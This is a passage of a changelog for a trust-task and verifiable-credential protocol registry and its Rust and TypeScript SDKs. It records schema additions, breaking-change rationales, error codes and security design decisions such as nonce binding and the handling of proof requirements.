  recognised the issuer, indefinitely.

  `0.2` requires a presentation holder-signed with `proofPurpose:
  authentication`, committing to the single-use nonce from
  `vtc/auth/recognise/challenge` and naming the recognising community's DID as
  `domain`. Three properties, none redundant: the holder signature proves
  possession of the subject key, the nonce defeats replay, and `domain` stops
  a presentation minted for one community being spent at another. Consumers
  MUST also refuse unless the holder is the credentials' subject.

- **`vtc/join-requests/submit/0.2`** — returns a `verdict` instead of
  `status: "pending"`.

  A submission has four outcomes; `0.1`'s `const: "pending"` could express
  one. A policy that admitted outright, refused outright, or needed more
  evidence had to be reported as pending or not at all.

  The distinction that matters most is `refer` versus `requestMore`: both mean
  "not decided", and they place the next action with different parties —
  `refer` waits on the community, `requestMore` waits on the applicant and
  names what it needs. An applicant told "pending" cannot tell whether to wait
  or to act.

- **`vtc/_shared/0.1/ceremony`** — new shared component defining `Verdict`,
  `VerdictEffect` and `VerdictWith`, because the four outcomes are the same
  wherever a policy decides something about an applicant.

  `VerdictWith` is one flat object whose members are effect-dependent by prose
  rather than by `if`/`then` per effect — a deliberate trade of schema
  strictness for a generated type that does not need a discriminated union per
  ceremony family. Consumers MUST branch on `effect`, not on which members
  happen to be present.

### Changed

- **`vtc/auth/recognise/0.1`** and **`vtc/join-requests/submit/0.1`** are now
  `retired`, declaring `supersededBy` their `0.2`.

  Both breaking — a required member replaced — but released as MINOR
  increments under SPEC §5.2, which permits that for `draft` artifacts.

## [0.11.11] - 2026-08-25

### Added

- **`vtc/install/claim/start/0.2`** and **`vtc/install/claim/finish/0.2`** —
  the first-admin enrolment pair without the DID-binding challenge and
  signature.

  `0.1` required the installer to sign a 32-byte server challenge with the
  candidate `did:key` and submit the signature at `finish`. Two things are
  wrong with that. The admin DID is *derived from* the passkey's public key,
  so a signature by that key proves nothing the WebAuthn attestation has not
  already proven — it is one key asserting control of itself, twice. And it
  cannot be produced: WebAuthn never exposes the credential private key to
  the page, so the only way to satisfy `0.1` is to reach into a software
  authenticator for private-key material, which is what a hardware
  authenticator exists to prevent.

  Proof of control in `0.2` is the attestation, and the DID follows from the
  key it attests. The `bindingInvalid` error code is kept and now refers to
  the attestation alone.

  Breaking — two required members removed — but released as a MINOR increment
  under SPEC §5.2, which permits that for `draft` artifacts.

### Changed

- **`vtc/install/claim/start/0.1`** and **`finish/0.1`** are now `retired`,
  declaring `supersededBy` the `0.2` pair. A draft that cannot be implemented
  should not stay open for new adoption.

## [0.11.10] - 2026-08-25

### Added

- **`CommunityProfileView`** — a community profile *as read*, carrying
  `communityDid` and `createdAt` alongside every `CommunityProfile` member.

  `CommunityProfile` is the update-facing view and omits `communityDid` on
  purpose, so a patch cannot re-point a community's identity. That is right for
  a payload and wrong for a response: a client holding a profile had no defined
  way to learn which DID to verify that community's credentials against.
  `community/profile/show` and `community/profile/update` now return the view;
  the update payload keeps `CommunityProfile`, so the immutability is enforced
  by absence rather than by prose.

- **`CredentialReference`** — a pointer to an issued credential without the
  credential itself: `credentialId`, `issuedAt`, `expiresAt`.

  `Endorsement.issued` referenced `IssuedCredential`, whose own scope note says
  it is "returned by the party that minted the credential". A listing is not an
  issuance event, and requiring the signed credential in every row made a page
  grow with the size of the credentials rather than the number of them — fifty
  rows is megabytes. `Endorsement.issued` now references the pointer, and
  `endorsements/issue` gains a required `credential` member, because that is
  the one call whose caller has no other way to receive what was just minted.

- **`registry/diagnostics` response** gains the messaging and transport half:
  `syncerEnabled`, `syncerRunning`, `syncerRestarts`, `messagingStatus`,
  `vtaDid`, `mediatorUrl`, `mediatorDid`, `registryTransport` and `transports`,
  with new `TransportStatus` and `RegistryTransport` components.

  `syncerEnabled && !syncerRunning` is "spawned but dead" and no queue count
  reveals it; a rising `syncerRestarts` is the crash-loop signal that otherwise
  looks like a healthy idle queue. `TransportStatus` keeps `advertised` and
  `serviceable` separate because advertised-but-not-serviceable is the broken
  state a single boolean hides.

- **`CeremonyManifest.factsTemplate`** — the skeleton of the decision input a
  ceremony evaluates, which is the difference between rendering a form and
  simulating the decision it produces.

- **`website/files/list` item `etag`** — an opaque content hash matching the
  `ETag` a direct read returns, so a client can detect a change without
  downloading the body.

- **`website/generations/list` item `deployedAt` and `sizeBytes`** — a rollback
  target is chosen by *when* far more often than by number, and size
  distinguishes a real deployment from a truncated one.

- **`install/claim/start` payload `claimSecret`** — the out-of-band second
  factor on a claim. The install URL alone is deliberately insufficient, so a
  stolen or forwarded link cannot claim the passkey by itself. Optional in the
  schema, because a maintainer may issue tokens without one, but a maintainer
  that issues one MUST require it.

All additive on the wire, so a patch bump — but see *"A patch bump promises
wire compatibility, not source compatibility"* in CONTRIBUTING-SPECS.md.
`Endorsement.issued` changing type is the sharper edge here: consumers reading
`issued.credential` on a listing must read `endorsements/issue`'s new
`credential` member instead.

## [0.11.9] - 2026-08-25

### Added

- **`CommunityProfile.personhood`** and the matching
  `vtc/community/profile/update/0.1` payload member — what a community's
  governance asserts about the personhood of its members.

  DTG Credentials §Personhood Credentials puts PHC status in governance rather
  than in the credential — *"PHC status is determined by governance and trust
  registries, not by credential structure"* — so a verifier deciding whether a
  membership credential carries personhood weight is told to read the
  community's published position. Until now there was nowhere to publish it:
  the profile that a `show` returns and an `update` sets had no member for the
  one thing the credential spec says not to read off the credential.

  The new `PersonhoodGovernance` component carries `realHuman`,
  `singleMembership`, `acceptedIdvps` and `governanceFrameworkUrl`. Every
  member is a declaration rather than an enforcement; absent means no position
  has been published, which is not the same as asserting the negative. The
  update payload replaces the whole object rather than merging, because a
  partial update would leave a verifier unable to tell an unset member from a
  cleared one.

- **`CommunityProfileSnapshot.personhood`** — the same position, carried
  through a portable config export so a restore does not silently drop it.
  Governance state, unlike `registryStatus`, which stays absent from the
  snapshot because reachability belongs to a running maintainer rather than to
  exported state.

  Both components are `additionalProperties: false`, so one absent property put
  four tasks off their own schemas at once: `community/profile/show`,
  `community/profile/update`, `config/export` and `config/import`.

  Additive on the wire, so a patch bump — but see *"A patch bump promises wire
  compatibility, not source compatibility"* in CONTRIBUTING-SPECS.md: consumers
  building `CommunityProfile` or `CommunityProfileSnapshot` with struct-literal
  syntax will need one line each.

## [0.11.8] - 2026-08-24

### Added

- **`MemberResponse`** gains `personhood`, `personhoodAssertedAt`,
  `joinedViaInvitation`, `memberVmcId` and `memberVmcReceivedAt` — member state
  that consumers already receive and no schema described.

  `personhood` is the load-bearing one: a community that recognises members of
  another may gate on it, so a consumer that cannot read it cannot make that
  decision. `memberVmcId` distinguishes a membership the community has
  *asserted* from one the member has *acknowledged*, which is a real
  difference and was invisible.

  The component carries `additionalProperties: false`, so five absent
  properties put `members/list` and `members/update` off their own schemas at
  once.

- **`EndorsementType.createdByDid`** — who registered a type. An endorsement
  vocabulary is community-defined and shapes what every later endorsement can
  claim, so its author is audit-relevant in a way its creation time alone is
  not.

- **`vtc/members/update/0.1` payload `label`** — an operator-facing display
  name, editable unlike the DID it labels. `null` clears it.

- **`vtc/join-requests/decide/0.1` response `vmc` and `roleVec`** — the
  credentials an admitting decision issued, delivered inline. The alternative
  is a round trip whose only purpose is to collect something the community
  already held when it decided. Both absent on a refusal.

  Worth recording how this hid: the **refusing** arm always conformed, so a
  witness built from a rejection passed green over the whole divergence.

  All additive to schemas that previously forbade these members, so any
  document that validated before still validates.

## [0.11.7] - 2026-08-24

### Added

- **`vtc/relationships/publish` `pop`** (both `0.1` and `0.2`) — proof that the
  caller controls the key behind the VRC's `issuer`, when that is not the party
  issuing the document.

  An edge may be published under a relationship DID: an identifier scoped to
  one counterparty, which names no member. The community still needs to know a
  member published it, and the document's own `proof` says only that a member
  sent it, not that they control the credential's issuing key. Without this,
  any member ever handed a VRC could publish another party's edge.

  Bound to the enclosing document's `id` (SPEC §4.3) and the credential's
  digest, so an authorization cannot be replayed into another document or moved
  to another credential. Omitted when the VRC's `issuer` is the document's
  issuer, where the document's proof already establishes control.

  Consumers MUST NOT retain it after verifying. It answers one question at one
  moment, and storing it accumulates a durable link between the publishing
  member and a relationship DID that names nobody — the correlation publishing
  under a relationship DID exists to avoid.

  Additive: an optional member on a payload that previously forbade it.

## [0.11.6] - 2026-08-24

### Added

- **`JoinRequest.decision`** and **`JoinRequest.vpClaims`** — the applicant's
  half of a refusal, and the policy projection of their presentation.

  `decision` carries `code`, optional `reason` and `decidedAt`, and is distinct
  from `policyDecision`: that one records the community's internal verdict,
  while this one is written by **both** rejection paths — a policy auto-deny at
  submit and an admin's later refusal — so a client reads one shape instead of
  reconciling two.

- **`vtc/join-requests/status/0.1` response `code`, `reason`, `decidedAt`** —
  the same refusal detail on the poll an applicant actually makes, present only
  when `status` is `rejected`. A consumer MUST NOT emit them beside any other
  status: they assert that a decision was taken, and returning them with
  `pending` would tell an applicant they had been refused when they had not.

### Changed

- **`vtc/join-requests/status/0.1` payload `requestId` is no longer required.**
  An applicant whose first reply was lost never received an id, and a poll
  resolved from their own authenticated DID is the only form available to them
  — a refusal they cannot ask about is a refusal they cannot act on. A consumer
  given the id MUST prefer it over inferring the request from the caller.

  Relaxing a required member is additive for producers: every document that
  validated before still validates. A consumer that assumed `requestId` was
  always present now has a case to handle, which is the point.

## [0.11.5] - 2026-08-24

### Added

- **`CommunityProfile.relationshipIdentifierDefault`** and
  **`CommunityProfileSnapshot.relationshipIdentifierDefault`** — the identifier
  form a community declares it expects members to issue relationship
  credentials under: `attributed` (the member's membership DID, so an edge
  names them) or `pairwise` (a relationship DID unique to each counterparty).

  A declaration rather than an enforcement. The member still chooses per
  relationship, and a community that wants to require one form does so in its
  own policy. It exists so a client can read the community's expectation
  *before* minting rather than discovering it from a rejection.

  Both components carry `additionalProperties: false`, so a single absent
  property put three tasks off their own schemas —
  `vtc/community/profile/update`, `vtc/config/export`, and `vtc/config/import`,
  the last because an import replays the document an export produced.

- **`vtc/community/profile/update/0.1` response `fieldsChanged`** — the members
  the patch actually changed, in their wire spelling; empty when the submitted
  values matched what was stored. Lets a caller tell a no-op from an applied
  change without diffing the returned profile against the one it sent.

  Consumers MUST reject a `relationshipIdentifierDefault` outside the two
  defined values rather than storing it: the value is published to clients, and
  one they cannot interpret is worse than no declaration at all.

  Additive to schemas that previously forbade these members, so any document
  that validated before still validates.

## [0.11.4] - 2026-08-23

### Added

- **`vtc/members/removal-notice/0.1`** — a community tells a member it removed
  them: on whose authority, when, and why.

  Removal is the most consequential thing a community does to a member and, so
  far, the one it delivered with the least information — none. The only signal a
  removed member could observe was a side effect, the revocation bit on their
  membership credential flipping, from which they had to infer their own removal
  and could learn nothing about the reason.

  Deliberately not a receipt. `vtc/members/self-remove-receipt` answers a request
  the member made and is correlated to it; this answers nothing, because the
  member did not ask, is not waiting, and may well be offline. That asymmetry is
  what drives the rest of the design: `decidedBy` and `reason` are carried here
  and not there, because a departing member already knows why they left.

  `proof` is REQUIRED rather than RECOMMENDED. This is the one member-facing
  message whose value depends on being shown to somebody else — an appeal, a
  dispute, another community assessing a rejected applicant. Authenticated
  transport establishes the sender to the recipient and stops there, so an
  unsigned notice would evidence nothing once forwarded.

  The spec also states a delivery property rather than a transport: the act the
  notice reports is the act that ends the member's ability to ask about it, so a
  producer cannot rely on the member being reachable at that moment and cannot
  offer a poll as the fallback — the endpoint that would answer is the one that
  now refuses them.

## [0.11.3] - 2026-08-22

### Changed

- **`vta/app-state/*` — `vta/app-state:permissionDenied` is withdrawn.** It was
  declared as an *extended* code for a failure the framework already names as a
  standard one (SPEC §8.3), so a consumer switching on `permissionDenied` would
  not have matched it, and its `Extended` classification maps to `taskFailed` —
  a strictly worse signal than the standard code it duplicated. A conforming VTA
  answers an unauthorized caller with the standard code.

- **`vta/app-state:contextNotFound` is restated as OPTIONAL.** It reads as a
  diagnostic available to a maintainer whose authorization model can tell "no
  such context" from "not permitted to reach it". Where the ACL enumerates the
  contexts a caller may act in — the shape the reference VTA uses — both
  conditions are the same answer, and the code is never emitted. The prior
  wording made it a MUST that such a maintainer could not satisfy.

  No payload, response, or generated type changes; the affected specs' declared
  `errorCodes` and their Conformance prose do.

## [0.11.2] - 2026-08-22

### Added

- **`vta/app-state/{get,put,list,delete,get-many,put-many}/1.0`** — a third
  store on the VTA, beside the secrets vault and the credential vault, for
  versioned, namespaced, per-context JSON that an application owns and the VTA
  does not interpret.

  Records are addressed by `(contextId, namespace, key)`. The namespace scopes
  one application so several tools can share a context without colliding, and is
  the seam a per-namespace grant would later use — which is why it is part of
  the address rather than a prefix convention on the key.

  Three properties are what make this a store rather than a field on an existing
  one. `version` is a monotonic counter maintained **per `(contextId,
  namespace)`**, not per record, so one number is simultaneously the
  optimistic-concurrency token `expectedVersion` compares against and the
  watermark `sinceVersion` compares against; a per-record counter could serve the
  first but not the second. A failed precondition returns the maintainer's
  *current version and value* with the rejection, because a bare rejection
  obliges a re-read and the re-read races the next write. And `delete` leaves a
  versioned tombstone, without which a consumer pulling from a watermark never
  learns of a deletion and resurrects the record on its next rebuild.

  Agent memory is deliberately untouched: `MemoryItem` has no version to hang a
  precondition on and its `list` returns the whole context, but the settling
  argument is that "forget everything" must stay a safe thing to ask an agent,
  which it cannot be if account state lives there.

  Blobs are deliberately out of scope in 1.0 — adding a `blobRef` later is
  additive, and nothing in the first consumer's requirements needs one.

## [0.11.1] - 2026-08-20

### Added

- **`vta/webvh/servers/retire-orphan/0.1`** — the remedy for the one divergence
  `vta/webvh/servers/reconcile` can name but nothing could repair.

  An orphan is a slot a hosting server serves for an agent that has no record of
  it. No ordinary delete reaches one: every delete addresses a DID via its local
  record, to find the server and the signing keys, so the lookup fails before a
  request leaves the agent. Nor can the producer remove it directly — the agent
  holds the server credentials, not the producer. The slot is visible to both
  parties and removable by neither.

  The task's safety rests on the agent re-deriving orphanhood itself rather than
  accepting the producer's word: a live DID has a record, and the record makes
  the refusal automatic. The spec also forbids performing it on a sweep, because
  the signal a sweeper would act on is an *absence*, and absences are produced by
  bugs as readily as by orphaning.

## [0.9.0] - 2026-08-16

### Changed — BREAKING

- **`consume_inbound` now performs SPEC.md §7.2 item 2, and takes a
  `PayloadPolicy` to say how.** The function gains a third positional argument
  (`PayloadPolicy::Validate(&validator)` or
  `PayloadPolicy::<NoValidator>::AcceptUnvalidated`) and a seventh generic
  parameter. Every call site must be updated; `cargo check` finds them all.

  The policy is required rather than defaulted because the honest answer to
  "does this consumer validate?" was previously "no, and nothing said so". The
  crate deliberately does not bundle a JSON Schema engine — the same reason it
  bundles no cryptosuite — so the validator is yours to supply via the new
  `PayloadValidator` trait. `crate::validate::against_schema` (feature
  `validate`) is a ready-made implementation.

  **What this actually buys you in Rust is narrower than it sounds, and the
  docs now say so.** Deserializing into the generated types already enforces
  required members, member types, `additionalProperties: false`, and the
  `pattern` / `minLength` constraints typify emits as validating newtypes. The
  residue is what a Rust type cannot express — `minProperties`, `minItems` on
  an optional array, conditional subschemas. That residue is what `Validate`
  catches. (The TypeScript binding was in a far worse position: its types erase
  at runtime, so nothing was enforced at all. Both libraries now take the
  policy as a required argument so the two reach the same verdict.)

- **`ValidatedPayload::SCHEMA_JSON` is gone.** The schema moved to
  `Payload::PAYLOAD_SCHEMA: Option<&'static str>`, emitted unconditionally
  rather than behind the `validate` feature — it is a `&'static str` and costs
  no dependency, and gating it was what left the schema unreachable to anyone
  who had not already opted in. `ValidatedPayload` is now a blanket impl over
  every `Payload`, replacing ~300 generated impl blocks; `validate_value` is
  unchanged and still feature-gated.

- **`schema_index::schema_for` is no longer behind the `validate` feature**,
  for the same reason.

### Added

- **`Payload::PAYLOAD_SCHEMA`** on both the request and the **response**
  variant. Response payloads previously had no schema at all — the defect in
  #230 was reported against a response.
- **`PayloadValidator`**, **`PayloadPolicy`**, **`NoValidator`** (pins the type
  parameter on the `AcceptUnvalidated` path, which carries no validator to
  infer from).

## [0.8.2] - 2026-08-16

### Changed

- **`witness/session/submit` — the `vwc` member's pairing rule is stated in
  full.** A Verifiable Witness Credential's `taskContext` names the session
  document by `id`; its `taskDigestMultibase` must now also be that document's
  *task digest* (SPEC.md §4.9.3 — JCS over the document with its top-level
  `proof` removed, multihash, multibase). The `id` locates, the digest binds.
  Descriptive text only: `vwc` is opaque to this crate, the credential schema
  belongs to DTG Core Credentials, and no generated type, constant, or wire
  shape changes. Consumers relying on `SCHEMA_JSON` byte-equality across
  versions will see the embedded description strings differ.

## [0.8.1] - 2026-08-16

### Added

- **`trust-task-ok/0.1`** payload types, generated from the new registry entry —
  the courtesy acknowledgement reserved at SPEC §8.6 since framework 0.1.

  Additive in both libraries: a new module and its exports, no change to any
  hand-written runtime type. Adding it required no new error code and widened no
  enum, which is why this is a patch rather than the workspace event 0.8.0 was.

  Note for consumers: the acknowledgement is deliberately weak. SPEC §8.6 makes
  it normative that a producer MUST NOT rely on receiving one and that the
  absence of one carries no information, so nothing in this crate treats it as a
  signal — it is parsed and surfaced, never awaited.

## [0.8.0] - 2026-08-16

### Added

- **`StandardCode::Cancelled`** — the `cancelled` code introduced by framework
  0.4 (SPEC §8.3), for a consumer that stops a task on its own initiative.
  Deliberately distinct from a producer-requested cancellation, which is
  answered by a response to the `trust-task-control` document: without the
  distinction no party, and no auditor reading the retained documents, could
  tell a withdrawal from a refusal.

- **`trust-task-control/0.1`** payload types, generated from the new registry
  entry — the task-control request of SPEC §11 (`cancel`, `suspend`, `resume`).

### Changed

- **BREAKING for TypeScript consumers, additive for Rust.** Adding a standard
  code widens `@openvtc/trust-tasks`'s `StandardCode` string-literal union,
  which breaks exhaustive `switch` statements there. On the Rust side
  `StandardCode` has been `#[non_exhaustive]` since 0.7.0, so the same addition
  is additive and `trust-tasks-https` compiled unchanged. Both libraries move
  to 0.8.0 together to keep their versions in step, per CLAUDE.md.

- **The SDK now emits `trust-task-error/0.5`** (was `0.4`). `cancelled` is
  absent from `0.4`'s code enum and does not match its extended-code pattern,
  so a document carrying it would not validate as `0.4`. Per SPEC §5.2
  forward-minor compatibility a `0.4` consumer SHOULD accept it.

- **`trust-tasks-https` maps `cancelled` to HTTP 422** — the same bucket as
  `taskFailed`, because a deliberate stop is neither a server fault nor a
  malformed request.

## [0.7.0] - 2026-08-15

### Added

- **`StandardCode::IdConflict`** — the `idConflict` error code introduced by
  framework 0.4 (SPEC §8.3). A consumer emits it for a document whose `id`
  matches one it has already accepted but whose content differs: the case SPEC
  §7.2 item 11 requires be distinguished from a retry, which is absorbed
  silently.

### Changed

- **BREAKING. `StandardCode` is now `#[non_exhaustive]`.** Downstream `match`
  expressions over it must add a wildcard arm. This is the last time adding a
  standard error code will be a breaking change: the framework introduces one
  from time to time, and without the attribute every such addition forces a
  major bump on every consumer. Taking the break once buys minor bumps
  thereafter.

- **BREAKING. The SDK now emits `trust-task-error/0.4`** (was `0.3`). It has to:
  `idConflict` is absent from `0.3`'s code enum and does not match its
  extended-code pattern, so a document carrying it would not validate as `0.3`.
  Per SPEC §5.2 forward-minor compatibility a `0.3` consumer SHOULD accept it.

- **`trust-tasks-https` maps `idConflict` to HTTP 409**, and its status table
  now carries a wildcard arm mapping any future unmapped code to 500 — a
  server-side failure to keep up with the framework is not a client error.

## [0.6.5] - 2026-08-15

### Added

- **`vault/_shared/0.3`, `vault/{get,list,upsert}/0.3` and
  `provision/integration/0.3`** — the remaining bare-hex digests converged onto
  the framework's `DigestMultibase`, finishing the sweep #214 began.

  `VaultEntry.attachments[].sha256` becomes `digestMultibase`, and
  `provision/integration`'s `summary.digest` likewise. Both were lowercase-hex
  SHA-256, which hard-codes one algorithm into the wire contract and names no
  base encoding. Unlike the credential digests in #214 these are taken over
  opaque **bytes**, so no canonicalization defect was being fixed — the encoding
  argument alone.

  The vault change arrives through the shared component, so the three specs
  exposing `VaultEntry` re-pin to `vault/_shared/0.3` and bump with it (SPEC
  §5.4's coupling rule). `vault/proxy-login` and `vault/release` stay on `0.2`:
  they reference only `SiteTarget` and `SecretKind` and never expose an
  attachment digest, which §5.4 explicitly permits.

  Additive to the library — `0.1` and `0.2` of each remain published and
  generated.

## [0.6.4] - 2026-08-15

### Fixed

- **`Payload` aliased the wrong type in the TypeScript bindings** for 14
  published specifications. `scripts/build-ts-bindings.mjs` identified a
  schema's root type by taking the *first* `export interface|type` in the
  compiled output; where a `$ref`'d shared definition hoisted ahead of the root,
  it won — so `chat/message/0.1`, `trust-ceremony-receipt/0.1`, `audit/*`,
  `task-consent/*`, `consent/request/1.0`, `vrc/relationships/issue/0.1` and
  `witness/session/submit/0.1` each exported `type Payload = DigestMultibase`,
  a `string`, in place of their request payload interface.

  The root is now identified by the name the compiler derives from the schema's
  own `title`, used only when that name is actually present in the output. A new
  build-time invariant rejects an object-rooted schema whose root resolved to a
  bare alias, which is the shape this failure always takes.

  Not treated as a breaking change: the old alias was unusable. Assigning a real
  payload to a `string` does not compile, so no correct consumer could have
  depended on it. Nothing in the Rust bindings was affected — `trust-tasks-rs`
  0.6.4 is unchanged in content and moves only to keep the two libraries in
  step, per the versioning convention in CLAUDE.md.

## [0.6.3] - 2026-08-15

### Added

- **`vtc/relationships/request/0.2`, `publish/0.2` and `list/0.2`** — the VRC
  digest converged onto the framework's `DigestMultibase`. `0.1` carried
  `vrcSha256`, a bare lowercase-hex SHA-256, which hard-codes one algorithm into
  the wire contract, names no base encoding, and — for a JSON credential — named
  no canonicalization, so two conforming implementations could compute different
  values for the same VRC. `0.2` carries `vrcDigestMultibase` over the RFC 8785
  canonicalization. Breaking on the wire, released as a `MINOR` increment under
  SPEC §5.2's `draft` allowance; `0.1` remains published and generated, so this
  is additive to the library. All three also move to `targetFrameworkVersion`
  0.4.

  The three move together because their digests are meant to be the same value:
  `request` reports it on issuance, `publish` on lodging, `list` per entry.

## [0.6.2] - 2026-08-15

### Added

- **The witnessed relationship exchange** — bindings for four new specs:
  `vrc/relationships/propose`, `vrc/relationships/issue`, `witness/session` and
  `witness/session/submit`. Two people establish a peer-to-peer relationship
  under pairwise DIDs and issue each other a Verifiable Relationship Credential;
  where they agree to it, each opens its own session with a witness, which
  attests the exchange in a Verifiable Witness Credential. Additive: four new
  payload modules and schema-index entries, nothing existing moves.

  `witness/session/submit` is the first specification whose `#response` is
  designed as retained third-party evidence — it declares `proof` REQUIRED on
  both variants, so `IS_PROOF_REQUIRED` is `true` on the response impl as well
  as the request.

## [0.6.1] - 2026-08-14

### Added

- **`vta/webvh/servers/reconcile/0.1`** — bindings for the new spec. A producer
  asks an agent to compare the DIDs a hosting server holds for it against the
  DIDs it has records for, and to report the divergences in both directions.
  Additive: new payload module and schema-index entry, nothing existing moves.

## [0.6.0] - 2026-08-10

### Changed

- **BREAKING (behavioural).** `DigestMultibase` now accepts only the two
  multibase headers W3C Controlled Identifiers 1.0 §2.4 normatively requires —
  `z` (base58btc) and `u` (base64url-no-pad) — and enforces each alphabet rather
  than assuming it. Values a consumer previously accepted (base32, base16,
  base64pad, and strings that were not valid base58 at all) now fail to parse.
  The wire format is unchanged for conforming values; this is the
  behaviour-against-unchanged-format case the versioning note at the top of this
  file describes.

  CID permits other headers but states interoperability "is not guaranteed"
  with them, and a registry whose purpose is interoperability should not mint
  digests a conforming verifier may be unable to read.

## [0.5.1] - 2026-08-09

### Added

- `trust_ceremony_receipt::v0_1` — bindings for the newly published
  `trust-ceremony-receipt/0.1` specification, the evidence artifact for a
  completed ceremony enactment. Purely additive: no existing type changed.

## [0.5.0] - 2026-08-09

### Added

- `Ceremony` and `CeremonyPrev`, and an optional `ceremony` field on
  `TrustTask<P>` — the framework 0.4 envelope member recording that a document
  is one step of a Trust Ceremony (SPEC.md §4.11). `TrustTask::respond_with` and
  the error-response builders carry it forward, so the response and any
  rejection stay inside the enactment the request belonged to (§7.1).

### Changed

- **BREAKING.** `TrustTask<P>` gains a field, so struct-literal construction and
  exhaustive destructuring of the envelope no longer compile. `TrustTask::new`
  is unaffected. Documents are unaffected on the wire: the member is optional,
  a document without it is fully conforming, and one carrying it round-tripped
  through `extra` before this release.

## [0.4.1] - 2026-08-09

### Added

- `trust_task_next_step::v0_1` — bindings for the newly published
  `trust-task-next-step/0.1` specification, the framework response type a
  consumer returns when a task was understood but is blocked, naming what it
  expects in order to proceed. Purely additive: no existing type changed.

## [0.4.0] - 2026-08-09

### Changed

- **BREAKING.** Digest-carrying payload members are now the generated
  `DigestMultibase` newtype rather than `String`. Affects `audit/list`,
  `audit/verify`, `chat/message`, `consent/request`, `policy/evaluate` and
  `task-consent/{request,decision,granted}`. Construct via `TryFrom<&str>` /
  `FromStr`, which validate the multibase-multihash form at the boundary; a
  previously-accepted raw hex digest now fails to parse.

  The registry converged these fields on a multibase-encoded multihash over the
  RFC 8785 (JCS) canonicalization — the W3C VCDM 2.0 `digestMultibase` encoding,
  matching what `vta/credentials/issue` already used and what `did:webvh` uses
  for its SCIDs. The algorithm now travels in the multihash instead of being
  fixed by the schema.

## [0.3.0] — 2026-08-08

The framework 0.3 release. Four spec changes land together, and the leading
component moves because the document envelope gained members — adding a public
field to `TrustTask` breaks struct-literal construction.

Bumped as one workspace event, as the versioning policy warns: `trust-tasks-rs`
0.3.0, `trust-tasks-https` / `-didcomm` / `-proof` / `-tsp` 0.3.0,
`trust-tasks-capability-client` 0.2.0 (its own line), and
`@openvtc/trust-tasks` 0.3.0.

### Migration

- **`TrustTask` gained `parent_thread_id`** and **`ErrorPayload` gained
  `in_response_to`.** Struct-literal construction of either needs the new field;
  `TrustTask::new` / `for_payload` and `ErrorPayload::new` are unaffected.
- **Error responses are now emitted as `trust-task-error/0.3`**, not `0.2`. The
  runtimes populate `inResponseTo`, and `0.2`'s payload schema is
  `additionalProperties: false`, so a document carrying it would not validate as
  `0.2`. Per SPEC §5.2 forward-minor compatibility a `0.2` consumer SHOULD
  accept a `0.3` document. Anything asserting the emitted Type URI needs
  updating.
- **`trust-tasks-didcomm` now sets the DIDComm `thid` from the document's
  `threadId`**, falling back to its `id`, where it previously always used `id`.
  A response now continues its request's DIDComm thread instead of starting a
  new one.
- `DidcommError` gained a `ThreadMismatch` variant.

### Added

- **`parentThreadId` (SPEC §4.9.2).** An optional envelope member naming the
  `threadId` of the exchange containing this one. Exchanges nest — a Trust Task
  run to complete a step of a broader interaction is still its own exchange —
  and nothing recorded that, so specifications were inventing per-family payload
  conventions for it. Carried onto responses and error responses, since the
  whole exchange shares one parent. One level of containment, matching DIDComm's
  single `pthid`.
- **Per-variant proof declarations (SPEC §7.3 item 8).** `proofRequirement` now
  accepts a `request` / `response` pair as well as a single value. A response
  retained as evidence can need a proof where the request that triggered it does
  not, and the reverse is equally common; one value forced the stricter onto
  both. The floor derived from the side-effect and exposure classes splits the
  same way — `destructive` and `actsAsSubject` constrain the request,
  `discloses: secret` the response.
- **`inResponseTo` on the error payload (SPEC §8.2).** An error response
  correlated back only by `threadId`, which means something to a party that saw
  the request and nothing to anyone else, so a retained error named neither the
  task it terminated nor the instance. Optional in `trust-task-error/0.3` so a
  `0.2` consumer's output stays valid; a future major will require it. The `id`
  is withheld under `identityMismatch`, per §8.1.
- **`bindings/didcomm/0.2`** maps `thid` / `pthid` onto `threadId` /
  `parentThreadId`. Agreement is required only when both values are explicitly
  present — the layers default into their own identifier spaces, so an
  unconditional rule would reject conforming exchanges. A disagreement is
  `malformedRequest`, not `identityMismatch`: no party's identity is contested.
- **Naming an exchange from outside the framework (SPEC §4.9.1).** A citation
  treating an exchange as evidence names the innermost exchange that attests the
  event, by the `id` of the document that initiated it.
- **The document envelope schema now exists and resolves.** SPEC §7.2 item 1
  required consumers to validate against a schema at
  `https://trusttasks.org/spec/trust-task/<M.m>` that had never been published,
  and no Type URI honoured content negotiation at all — so item 2 was equally
  unimplementable and §7.3 item 7.5 unmet by every specification. Both fixed;
  the envelope schemas are validated against all 402 example documents in the
  registry.

## [0.2.60] — 2026-08-08

### Changed
- **Versioning policy restated.** The header of this file claimed the crate
  version tracked the `SPEC.md` framework version. That stopped being true when
  the framework moved to 0.3 while the libraries stayed on 0.2.x, and it was
  never quite the right claim: a framework revision can change the
  spec-authoring contract without touching a generated type, and the library can
  break its own API with no framework change at all. One number cannot answer
  both questions.

  The libraries now version by semver over their **own** API, independently of
  the framework. Read a document's framework version from the specification's
  `targetFrameworkVersion` (SPEC §7.3 item 3).

  Two consequences worth stating plainly, both now documented in CLAUDE.md:
  behavioural breaks count even when the wire format is unchanged (a spec that
  starts declaring `proof` REQUIRED makes a consumer reject documents it used
  to accept — that is breaking), and bumping the leading component is a
  workspace event, because five binding crates pin `trust-tasks-rs = 0.2`
  and must be updated and released with it.

  Documentation only; no code change.

## [0.2.59] — 2026-08-08

### Fixed
- **The root import of `@openvtc/trust-tasks` was broken, and had been since
  0.2.55.** `dist/index.js` re-exported every module with an extensionless
  relative specifier. The package is ESM, and Node requires an explicit
  extension on a relative ESM specifier — it does not probe for `.js` the way
  CommonJS resolution did — so `import … from @openvtc/trust-tasks` failed
  with `ERR_MODULE_NOT_FOUND`.

  Every check stayed green throughout: TypeScript's `Bundler` moduleResolution
  accepts the extensionless form and emits it verbatim, so `tsc --noEmit` saw
  nothing wrong. It went unnoticed because the package was types only — an
  `import type` is erased before it reaches Node, and bundlers tolerate
  extensionless paths. The 0.2.58 runtime is what made it fatal: real code
  that could not be imported.

  Subpath imports (`@openvtc/trust-tasks/acl/grant/0.1/payload`) were always
  fine; only the barrel was affected.

  `npm run smoke` now imports the built `dist/` from Node and exercises the
  pipeline through it, and runs in CI. A type-level check cannot cover this.

## [0.2.58] — 2026-08-08

No changes to `trust-tasks-rs` itself; the version moves to stay in step with
`@openvtc/trust-tasks`, which gains the TypeScript consumer pipeline.

### Added (TypeScript side)
- **`consumeInbound` — the SPEC §7.2 pipeline for TypeScript.** The npm package
  was types-only, so a TypeScript implementation had to hand-roll all eight
  §7.2 rules: expiry, recipient enforcement, the §4.8.1 identity cross-check,
